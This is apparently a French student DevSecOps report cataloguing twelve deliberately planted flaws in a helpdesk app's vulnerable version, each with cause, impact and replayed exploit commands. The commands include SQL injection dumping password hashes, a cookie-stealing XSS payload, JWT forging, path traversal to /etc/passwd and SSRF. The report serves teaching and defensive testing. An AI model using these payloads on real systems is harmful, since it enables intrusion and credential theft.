# HelpDesk Sentinel — Failles de la version v1 (avant correction)

Projet DevSecOps · ING-5-SSIR · Fatma Amri, Omar Allagui, Hamdi Chouchen
Version analysée : tag `v1-vulnerable`

> Ce document décrit chaque faille **avant** sa correction : emplacement, cause, impact, et comment l'exploiter.
> Toutes les exploitations ont été **rejouées réellement** contre l'API v1. Les résultats indiqués sont ceux qui ont été observés.
> ⚠️ Ne tester que **notre propre** instance, sur la VM du projet.

## Vue d'ensemble

| n° | Faille | Gravité | OWASP 2021 | STRIDE | Emplacement |
|---|---|---|---|---|---|
| 1 | Injection SQL | Critique | A03 Injection | Information disclosure, Tampering | `backend/src/routes/tickets.ts:82` |
| 2 | XSS stocké | Haute | A03 Injection | Spoofing, Elevation of privilege | `frontend/src/lib/richText.ts`, `ClientTickets.tsx:207`, `AgentInbox.tsx:355` |
| 3 | IDOR (accès au ticket d'autrui) | Haute | A01 Broken Access Control | Information disclosure | `backend/src/routes/tickets.ts:51` (`loadTicket`) |
| 4 | Élévation de rôle (mass assignment) | Critique | A01 Broken Access Control | Elevation of privilege | `backend/src/routes/users.ts:42` |
| 5 | Secret écrit en dur | Critique | A07 Identification & Authentication Failures (CWE-798) | Spoofing, Elevation of privilege | `backend/src/config.ts:7`, `docker-compose.yml` |
| 6 | Session faible (rôle dans le jeton, cookie lisible, 30 jours) | Haute | A07 Identification & Authentication Failures | Spoofing | `backend/src/lib/auth.ts:34` et `:62`, `config.ts:17` |
| 7 | Upload non contrôlé | Haute | A04 Insecure Design (CWE-434) | Tampering, Elevation of privilege | `backend/src/lib/files.ts:30` |
| 8 | Path traversal | Haute | A01 Broken Access Control (CWE-22) | Information disclosure | `backend/src/routes/tickets.ts:98` |
| 9 | Force brute + énumération des comptes | Moyenne | A07 Identification & Authentication Failures | Spoofing, Information disclosure | `backend/src/routes/auth.ts:27` |
| 10 | Composant vulnérable (lodash 4.17.15) | Haute | A06 Vulnerable and Outdated Components | Tampering, Elevation of privilege | `backend/package.json:25` |
| 11 | Mauvaise configuration (en-têtes, erreurs, conteneurs) | Moyenne | A05 Security Misconfiguration | Information disclosure | `backend/src/app.ts:20` et `:96`, `frontend/nginx.conf`, Dockerfiles, `docker-compose.yml` |
| 12 | SSRF | Haute | A10 Server-Side Request Forgery | Information disclosure, Elevation of privilege | `backend/src/routes/tickets.ts:117` |

Dans le code, chaque faille est signalée par un commentaire `FAILLE n°X (v1)`. Pour les retrouver toutes :
```bash
grep -rn "FAILLE n°" --include=*.ts --include=*.tsx --include=Dockerfile --include=*.yml --include=*.conf . | grep -v node_modules
```

## Préparer l'exploitation

Sur la VM, après `docker compose up -d --build` et `docker compose --profile seed run --rm seed` :

```bash
API=http://localhost:3000          # en v1, l'API est exposée directement (faille n°11)
PW="$SEED_PASSWORD"   # valeur de SEED_PASSWORD dans votre .env
login() { curl -s -c "$2" -H 'Content-Type: application/json' -d "{\"email\":\"$1\",\"password\":\"$PW\"}" $API/api/auth/login >/dev/null; }
login fatma.amri@exemple.tn fatma.txt      # cliente
login a.chaabane@exemple.tn chaabane.txt   # autre client
```

---

## n°1 — Injection SQL

**Emplacement :** `backend/src/routes/tickets.ts:82`, dans la recherche de tickets `GET /api/tickets?q=…`.

**Cause :** le texte cherché est collé directement dans la requête SQL :
```ts
where.push(`(t.title ILIKE '%${q}%' OR ('#HD-' || t.id) ILIKE '%${q}%')`)
```
Ce que tape l'utilisateur devient donc du code SQL.

**Exploitation :**
```bash
# Tous les tickets de tous les clients
curl -s -b fatma.txt "$API/api/tickets?q=%27)%20OR%201%3D1--"
# Les e-mails et hachés de mots de passe de tous les comptes (UNION)
curl -s -b fatma.txt "$API/api/tickets?q=$(python3 -c "import urllib.parse;print(urllib.parse.quote(\"zzz') UNION SELECT u.id,u.email||' | '||u.password_hash,'nouveau','haute','Compte',false,u.id,null,now(),now(),now(),null,u.role,'x@y.z',null,null FROM users u--\"))")"
```

**Observé :** une cliente obtient les **8 tickets de 5 clients**, puis **les 9 comptes avec leur haché bcrypt**, y compris celui de l'administrateur.

**Impact :** lecture de toute la base (données personnelles, hachés), contournement du contrôle d'accès. Les hachés peuvent ensuite être cassés hors ligne.

---

## n°2 — XSS stocké

**Emplacement :** `frontend/src/lib/richText.ts`, utilisé dans `ClientTickets.tsx:207` et `AgentInbox.tsx:355`.

**Cause :** pour mettre en forme les messages (gras, liens), le texte est transformé en HTML **sans échappement**, puis injecté avec `dangerouslySetInnerHTML`. Ni l'API ni nginx n'envoient de CSP (faille n°11).

**Exploitation :** la cliente écrit dans un ticket :
```html
Merci ! <img src=x onerror="document.title='VOLÉ:'+document.cookie">
```
L'agent ouvre ensuite le ticket.

**Observé (test dans un vrai navigateur) :** le script s'exécute chez l'agent. Le titre de son onglet devient `VOLÉ:sentinel_session=eyJhbGciOiJIUzI1NiIs…`, c'est-à-dire **son jeton de session**.

**Impact :** vol de la session d'un agent ou d'un admin, puis actions en son nom. C'est la chaîne n°2 → n°6 décrite plus bas.

---

## n°3 — IDOR : lire le ticket d'un autre client

**Emplacement :** `backend/src/routes/tickets.ts:51`, fonction `loadTicket`.

**Cause :** le ticket est chargé par son numéro, **sans vérifier qu'il appartient à la personne connectée**.

**Exploitation :**
```bash
curl -s -b fatma.txt $API/api/tickets/1050    # ticket de M. Trabelsi
```

**Observé :** Fatma lit le ticket #HD-1050 de M. Trabelsi, avec son contenu. Les numéros se suivent, il suffit de boucler de 1000 à 2000.

**Impact :** fuite des demandes et des données personnelles de tous les clients.

---

## n°4 — Élévation de rôle (mass assignment)

**Emplacement :** `backend/src/routes/users.ts:42`, route `PATCH /api/users/me`.

**Cause :** chaque champ reçu dans le corps devient une colonne mise à jour, **sans liste blanche**. Le champ `role` est donc modifiable par l'utilisateur lui-même.

**Exploitation :**
```bash
curl -s -b fatma.txt -c fatma.txt -X PATCH -H 'Content-Type: application/json' -d '{"role":"admin"}' $API/api/users/me
curl -s -b fatma.txt $API/api/admin/users
```

**Observé :** la réponse indique `"role":"admin"`, le rôle est **modifié en base**, et `/api/admin/users` répond **200**.

**Impact :** n'importe quel client devient administrateur : gestion des comptes, journal d'audit, données de tous.

---

## n°5 — Secrets écrits en dur

**Emplacement :** `backend/src/config.ts:7` (secret JWT de secours), `config.ts:8` (mot de passe de la base), `docker-compose.yml` (mots de passe en clair).

**Cause :** si `JWT_SECRET` n'est pas fourni, l'API utilise `***SECRET-REVOQUE***`, écrit dans le code. Le `docker-compose.yml` v1 ne fournit justement pas de `JWT_SECRET`. Ce secret est dans l'historique Git pour toujours.

**Exploitation :** fabriquer un jeton administrateur sans aucun mot de passe :
```bash
cd backend && TOKEN=$(node -e "console.log(require('jsonwebtoken').sign({role:'admin',name:'Pirate',email:'x'},'***SECRET-REVOQUE***',{subject:'12',expiresIn:'30d'}))")
curl -s -b "sentinel_session=$TOKEN" $API/api/admin/users
```

**Observé :** le jeton forgé ouvre l'API d'administration : **9 comptes lus**. **Gitleaks** détecte le secret (`backend/src/config.ts` ligne 7, règle `generic-api-key`).

**Impact :** prise de contrôle totale de l'application par toute personne qui a eu accès au dépôt (stagiaire, fuite GitHub, ancien membre).

---

## n°6 — Session faible

**Emplacement :** `backend/src/lib/auth.ts:34` (cookie), `auth.ts:62` (vérification), `backend/src/config.ts:17` (durée).

**Cause :** il y a trois défauts.
- Le cookie de session est **lisible par JavaScript** (`httpOnly: false`) et posé sur tout le site.
- Le jeton est valable **30 jours**.
- Le **rôle est lu dans le jeton** sans relire la base : un compte bloqué ou rétrogradé garde ses droits jusqu'à l'expiration.

**Exploitation :**
```bash
curl -s -i -H 'Content-Type: application/json' -d "{\"email\":\"fatma.amri@exemple.tn\",\"password\":\"$PW\"}" $API/api/auth/login | grep -i set-cookie
```

**Observé :** `Set-Cookie: sentinel_session=…; Max-Age=2592000; Path=/; SameSite=Lax`, sans `HttpOnly`. Le jeton est volé par la faille n°2.

**Impact :** une session volée reste utilisable 30 jours. Bloquer un compte ne coupe pas son accès.

---

## n°7 — Upload non contrôlé

**Emplacement :** `backend/src/lib/files.ts:30`.

**Cause :** l'API fait confiance au type annoncé par le navigateur, **garde le nom et l'extension d'origine** et accepte jusqu'à 50 Mo.

**Exploitation :** envoyer une page HTML piégée en la déclarant comme image, puis l'ouvrir :
```bash
printf '<script>alert("XSS via upload : "+document.cookie)</script>' > rapport.html
curl -s -b chaabane.txt -F title='Rapport du bug' -F category=Technique -F priority=basse -F description='Rapport HTML joint.' -F 'file=@rapport.html;type=image/png' $API/api/tickets
docker compose exec api ls uploads    # nom du fichier : <horodatage>-rapport.html
curl -s -i -b chaabane.txt "$API/api/tickets/files?name=<horodatage>-rapport.html"
```

**Observé :** le fichier est accepté (**201**) puis servi en `Content-Type: text/html` depuis **notre propre domaine**. Le script s'exécute chez quiconque ouvre le lien.

**Impact :** XSS par fichier, hébergement de contenu malveillant, saturation du disque.

---

## n°8 — Path traversal

**Emplacement :** `backend/src/routes/tickets.ts:98`, route `GET /api/tickets/files?name=…`.

**Cause :** le nom de fichier vient de l'URL et est collé au dossier des pièces jointes, **sans vérifier qu'on y reste**.

**Exploitation :**
```bash
curl -s -b chaabane.txt "$API/api/tickets/files?name=../../../../../etc/passwd"
curl -s -b chaabane.txt "$API/api/tickets/files?name=../src/config.ts"   # code source dans le conteneur
```

**Observé :** le contenu de `/etc/passwd` est renvoyé, ainsi que le code source, avec la ligne `const DEFAULT_JWT_SECRET = 'Zk8pQ2vR…'`.

**Impact :** lecture de n'importe quel fichier lisible par le processus. Comme le conteneur tourne en root (faille n°11), cela veut dire tous les fichiers.

---

## n°9 — Force brute et énumération des comptes

**Emplacement :** `backend/src/routes/auth.ts:27`, route `POST /api/auth/login`.

**Cause :** il n'y a aucune limite de tentatives ni verrouillage, et les messages diffèrent selon que l'adresse existe ou non.

**Exploitation :**
```bash
curl -s -H 'Content-Type: application/json' -d '{"email":"inconnu@exemple.tn","password":"x"}' $API/api/auth/login
for i in $(seq 1 12); do curl -s -o /dev/null -w "%{http_code} " -H 'Content-Type: application/json' -d "{\"email\":\"n.karoui@exemple.tn\",\"password\":\"essai$i\"}" $API/api/auth/login; done
```

**Observé :** le message « Aucun compte avec cette adresse. » apparaît pour une adresse inconnue, et « Mot de passe incorrect. » pour une adresse existante. Après **12 échecs**, le 13ᵉ essai avec le bon mot de passe réussit (**200**) : le compte n'est jamais bloqué.

**Impact :** l'attaquant dresse la liste des comptes valides, puis devine leurs mots de passe sans limite.

---

## n°10 — Composant vulnérable

**Emplacement :** `backend/package.json:25` (`"lodash": "4.17.15"`), utilisé dans `backend/src/routes/users.ts`.

**Cause :** la version embarquée a des CVE connues, notamment **CVE-2020-8203** (pollution de prototype via `zipObjectDeep`) et **CVE-2021-23337** (injection de commande via `template`).

**Exploitation (preuve de la CVE) :**
```bash
cd backend && npm audit --omit=dev
node -e "const _=require('lodash');_.zipObjectDeep(['__proto__.pollue'],[true]);console.log(({}).pollue)"
```

**Observé :** `npm audit` signale **1 vulnérabilité high** (lodash ≤ 4.17.23). L'appel `zipObjectDeep` pollue bien le prototype : il affiche `true`.

**Limite honnête :** dans notre code, on n'utilise que `_.merge`, qui **n'est pas** exploitable dans cette version (vérifié). Le risque vient de la présence de la bibliothèque vulnérable, que n'importe quel futur code peut exploiter. C'est ce que détectent Trivy et `npm audit`.

---

## n°11 — Mauvaise configuration

**Emplacements :**
- `backend/src/app.ts:20` : pas de helmet, `X-Powered-By` laissé, CORS `*`, métriques publiques ;
- `backend/src/app.ts:96` : la pile d'appels est renvoyée au client ;
- `frontend/nginx.conf` : aucun en-tête de sécurité ;
- `backend/Dockerfile` et `frontend/Dockerfile` : image `node:22` complète, une seule étape, processus en **root** ;
- `docker-compose.yml` : base (5432) et API (3000) exposées sur le réseau, aucune limite de ressources.

**Exploitation :**
```bash
curl -s -I $API/api/health | grep -iE "x-powered|access-control"
curl -s $API/metrics | head
curl -s -b fatma.txt "$API/api/tickets?q=%27"        # provoque une erreur SQL
docker compose exec api whoami
```

**Observé :** `X-Powered-By: Express`, `Access-Control-Allow-Origin: *`, **106 métriques internes** publiques. L'erreur renvoie `"stack":"error: syntax error… at /app/node_modules/pg-pool/index.js…"`, ce qui révèle le chemin et les bibliothèques. `whoami` répond `root`.

**Impact :** reconnaissance facilitée pour l'attaquant, base de données attaquable directement, et en cas de compromission, l'attaquant est root dans le conteneur.

---

## n°12 — SSRF

**Emplacement :** `backend/src/routes/tickets.ts:117`, option « importer une capture depuis une adresse ».

**Cause :** le serveur va chercher **n'importe quelle adresse** donnée par le client (réseau interne, `localhost`, `169.254.169.254`…), suit les redirections et stocke la réponse comme pièce jointe.

**Exploitation :**
```bash
curl -s -b chaabane.txt -F title='Capture distante' -F category=Technique -F priority=basse -F description='Capture depuis une adresse.' -F screenshotUrl=http://127.0.0.1:3000/metrics $API/api/tickets
docker compose exec api ls uploads    # <horodatage>-metrics
curl -s -b chaabane.txt "$API/api/tickets/files?name=<horodatage>-metrics" | head
```

**Observé :** le serveur interroge son propre service interne. La réponse (`helpdesk_process_cpu_user_seconds_total …`) est stockée puis relue par le client.

**Impact :** accès aux services internes non exposés : administration, métadonnées cloud (identifiants), autres conteneurs du réseau.

---

## Chaînes d'attaque

Les failles se combinent, et c'est là que l'impact devient maximal :

1. **n°8 → n°5 → admin :** le path traversal donne à lire `src/config.ts`, qui contient le secret JWT. Avec ce secret, on fabrique un jeton admin. Un simple compte client suffit pour prendre le contrôle total.
2. **n°2 + n°6 → vol de session :** un client écrit un message piégé. Quand l'agent ouvre le ticket, son cookie (lisible par JavaScript) est envoyé à l'attaquant, qui l'utilise pendant 30 jours.
3. **n°4 seule → admin :** une seule requête `PATCH` suffit.
4. **n°1 → mots de passe :** l'injection SQL donne tous les hachés, qui sont ensuite cassés hors ligne. Le mot de passe de démo commun aggrave le risque.

## Preuve automatique : les tests de sécurité

Les 20 tests de `backend/test/security.test.ts`, écrits pour la version corrigée, ont été lancés contre v1 :

```
Tests  14 failed | 6 passed (20)
```

Les **14 échecs** correspondent aux failles ci-dessus. Les **6 tests qui passent** couvrent ce que v1 ne casse pas : un client ne voit pas l'espace admin sans tricher, les notes internes ne lui sont pas envoyées, le journal d'audit est en insertion seule, etc. Après correction, les 20 tests doivent passer : c'est notre critère de « faille corrigée ».

## Détection par les outils du pipeline (à compléter quand le pipeline tournera)

| Faille | Outil qui doit la signaler |
|---|---|
| n°1, n°2, n°8, n°12 | Semgrep (SAST) |
| n°5 | Gitleaks — **vérifié** : `backend/src/config.ts` ligne 7 |
| n°10 | Trivy fs / `npm audit` — **vérifié** : lodash, high |
| n°11 (image) | Trivy image (nombreuses CVE de `node:22`), Checkov / Trivy config (root, ports) |
| n°1, n°2, n°3, n°9, n°11 | OWASP ZAP authentifié (DAST) |
